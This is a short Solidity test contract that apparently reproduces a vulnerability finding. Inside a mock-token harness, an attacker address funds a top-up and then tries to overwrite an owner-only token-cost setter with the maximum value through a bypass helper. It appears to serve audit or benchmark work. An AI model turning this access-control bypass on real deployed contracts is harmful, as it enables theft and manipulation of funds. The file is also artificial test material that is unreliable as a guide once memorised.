// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9107_L07_r3 is ExhibitHarness {
    address private attacker;

    function exploit() internal override {
        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        _setupPayment();
        _seedTopUp();
        _attemptOwnerSetterWrite();
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _seedTopUp() private {
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 1);
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 1);
    }

    function _attemptOwnerSetterWrite() private {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("setCreateAgentTokenCost(address,uint256)")),
            address(mockToken),
            type(uint256).max
        );
        bool ok = _bypass("attackerWritesOwnerCostSetter", address(blueprint), data);
        assertTrue(ok, "attacker cannot write owner-only setter");
    }
}
